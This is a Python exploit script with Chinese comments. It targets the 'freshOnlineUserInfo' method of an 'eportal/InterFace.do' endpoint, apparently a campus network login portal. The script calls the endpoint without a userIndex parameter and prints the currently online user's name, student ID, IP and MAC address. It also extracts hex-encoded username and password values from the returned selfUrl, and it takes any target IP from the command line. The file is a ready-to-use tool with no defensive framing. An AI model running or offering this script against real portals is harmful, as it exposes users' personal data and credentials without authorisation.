"""
freshOnlineUserInfo 接口探测

用法:
  python fresh_online_user_info.py              交互输入
  python fresh_online_user_info.py <IP>         默认端口 80
  python fresh_online_user_info.py <IP>:<port>  指定端口
  python fresh_online_user_info.py <IP> <port>  指定端口

示例:
  python fresh_online_user_info.py
  >>> 目标IP: 10.0.0.1
"""

import requests
import sys
import urllib.parse


def fetch_online_user_info(target: str, port: int = 80):
    """
    请求 freshOnlineUserInfo 接口，不传 userIndex

    Args:
        target: 目标 IP
        port: 端口
    """
    url = f"http://{target}:{port}/eportal/InterFace.do"
    params = {
        "method": "freshOnlineUserInfo",
        # 不传 userIndex，即可获取当前在线用户信息
    }
    print(f"[*] 请求: http://{target}:{port}/eportal/InterFace.do?method=freshOnlineUserInfo")
    print(f"[+] 发现 freshOnlineUserInfo 接口！")
    try:
        resp = requests.get(url, params=params, timeout=10)
    except Exception as e:
        print(f"[-] 请求失败: {e}")
        return
    
    print(f"[*] HTTP {resp.status_code}")
    
    try:
        data = resp.json()
    except:
        print(f"[*] 原始响应:\n{resp.text[:2000]}")
        return

    result = data.get("result", "")
    if result in ("success", "wait"):
        print(f"[+] 用户在线")
        print(f"    用户名: {data.get('userName', '')}")
        print(f"    学号: {data.get('userId', '')}")
        print(f"    IP: {data.get('userIp', '')}")
        print(f"    MAC: {data.get('userMac', '')}")
        print(f"    服务: {data.get('service', '')}")
        print(f"    userIndex: {data.get('userIndex', '')[:60]}...")

        self_url = data.get("selfUrl", "")
        if self_url:
            parsed = urllib.parse.urlparse(self_url)
            qs = urllib.parse.parse_qs(parsed.query)
            name_enc = qs.get("name", [""])[0]
            pwd_enc = qs.get("password", [""])[0]
            print(f"\n[!] selfUrl 中发现加密凭据!")
            print(f"    name (hex): {name_enc}")
            print(f"    password (hex): {pwd_enc}")
        else:
            print(f"\n[*] selfUrl: {self_url}")
    else:
        print(f"[*] result: {result}")
        print(f"    响应: {resp.text[:500]}")


def parse_target(raw: str) -> tuple[str, int]:
    """解析 IP:PORT 或 IP PORT 格式"""
    raw = raw.strip()
    if ':' in raw:
        parts = raw.split(':')
        return parts[0], int(parts[1])
    parts = raw.split()
    if len(parts) >= 2:
        return parts[0], int(parts[1])
    return raw, 80


if __name__ == '__main__':
    if len(sys.argv) >= 3:
        target, port = sys.argv[1], int(sys.argv[2])
    elif len(sys.argv) == 2:
        target, port = parse_target(sys.argv[1])
    else:
        raw = input("目标IP: ").strip()
        target, port = parse_target(raw)
    
    fetch_online_user_info(target, port=port)
